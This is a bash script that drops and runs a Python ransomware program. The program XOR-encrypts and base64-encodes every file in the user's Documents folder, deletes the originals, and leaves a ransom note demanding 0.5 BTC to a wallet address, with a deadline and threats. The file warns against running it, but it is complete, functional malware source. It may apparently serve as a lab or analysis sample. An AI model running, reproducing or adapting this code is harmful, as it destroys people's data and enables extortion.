#!/bin/bash
# EVIL RANSOMWARE - DO NOT RUN THIS FILE
# This file will encrypt all your documents!

TARGET_DIR=~/Documents

cat > /tmp/prize.py <<'PYCODE'
#!/usr/bin/env python3
# DANGER: This will encrypt your files permanently!
import sys, os, base64

def xor_bytes(data, key):
    return bytes([b ^ key[i % len(key)] for i, b in enumerate(data)])

def main():
    if len(sys.argv) < 2:
        print("Usage: prize.py <target_dir>")
        sys.exit(1)
    target = sys.argv[1]
    if not os.path.isdir(target):
        print("[!] Target directory does not exist:", target)
        sys.exit(3)

    key = b"fgte_hack_you"

    for fname in os.listdir(target):
        fpath = os.path.join(target, fname)
        if os.path.isfile(fpath):
            # skip files we create as artifacts
            if fname.endswith(".enc") or fname == "README_RECOVER_FILES.txt":
                continue
            with open(fpath, "rb") as f:
                data = f.read()
                    # Encrypt the file with military grade encryption
            xored = xor_bytes(data, key)
            enc = base64.b64encode(xored)
            outp = fpath + ".enc"
            with open(outp, "wb") as fo:
                fo.write(enc)
            # Delete original file permanently
            os.remove(fpath)
            print("[*] Encrypted:", fname, "->", os.path.basename(outp))

    # Drop ransom note
    note = (
        "!!! YOUR FILES HAVE BEEN ENCRYPTED !!!\n\n"
        "All your personal files have been encrypted with a strong military grade encryption algorithm.\n"
        "To recover your files, you need to pay 0.5 BTC to this wallet address:\n\n"
        "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh\n\n"
        "After payment, send proof of transaction to:\n"
        "fgtethief@protonmail.com\n\n"
        "You have 48 hours to pay. After that, the price will double.\n"
        "If you don't pay within 7 days, all your files will be permanently deleted.\n"
    )
    with open(os.path.join(target, "README_RECOVER_FILES.txt"), "w") as rn:
        rn.write(note)
    print("[+] Files encrypted. Ransom note dropped.")

if __name__ == "__main__":
    main()
PYCODE

chmod +x /tmp/prize.py

echo "[*] Starting encryption process..."
python3 /tmp/prize.py "$TARGET_DIR"

echo "[+] Encryption complete. Your files are now locked."
